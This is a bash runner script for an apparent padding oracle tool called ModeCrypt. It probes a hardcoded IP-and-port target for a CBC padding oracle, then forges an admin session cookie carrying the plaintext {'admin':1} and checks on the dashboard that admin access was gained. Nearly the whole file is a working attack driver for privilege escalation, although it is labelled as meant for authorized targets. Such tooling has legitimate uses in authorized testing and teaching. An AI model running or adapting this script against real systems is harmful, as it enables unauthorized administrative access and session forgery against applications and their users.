#!/usr/bin/env bash
# ModeCrypt CBC demo runner (authorized target only).
#
# Usage:
#   ./run_cbc.sh          # probe + forge + verify
#   ./run_cbc.sh probe    # only check for the padding oracle
#   ./run_cbc.sh forge    # only forge the admin token and verify it
#
# Everything you normally need to change lives in the block below.

set -euo pipefail
cd "$(dirname "$0")"

# ---------------------------------------------------------------------------
# Target settings
# ---------------------------------------------------------------------------
TARGET="http://173.230.128.67:30707"
ORACLE_FILE="oracle.json"

# A token that the target already accepts as "valid padding". It is only used
# for the probe step; forging does not need a real session.
SAMPLE_TOKEN="9092204713b096619c48be3f357631c3208ef62f89eb57ab15c99ef270cdd3d4"

# The plaintext we want the application to decrypt.
PAYLOAD='{"admin":1}'

# How the forged token is delivered and verified.
COOKIE_NAME="vault_session"
VERIFY_URL="$TARGET/dashboard"
VERIFY_MARKER="Admin Vault"

# Output and tuning.
REPORT_FILE="cbc-attack-report.json"
WORKERS="${WORKERS:-16}"
PYTHON="${PYTHON:-python3}"
# ---------------------------------------------------------------------------

export PYTHONPATH="${PYTHONPATH:-src}"

step="${1:-all}"

run_probe() {
  echo "== Step 1: is there a padding oracle? =="
  "$PYTHON" -m modecrypt.main cbc probe "$ORACLE_FILE" \
    --token "$SAMPLE_TOKEN" \
    --token-encoding hex \
    --authorized
}

run_forge() {
  echo "== Step 2: forge the admin token and verify it =="
  "$PYTHON" -m modecrypt.main cbc forge "$ORACLE_FILE" \
    --payload "$PAYLOAD" \
    --workers "$WORKERS" \
    --website "$TARGET" \
    --objective "Regular user performs the admin-only vault action" \
    --verify-url "$VERIFY_URL" \
    --cookie-name "$COOKIE_NAME" \
    --verify-marker "$VERIFY_MARKER" \
    --report "$REPORT_FILE" \
    --authorized
}

case "$step" in
  probe) run_probe ;;
  forge) run_forge ;;
  all)
    run_probe
    echo
    run_forge
    ;;
  *)
    echo "usage: $0 [probe|forge|all]" >&2
    exit 2
    ;;
esac
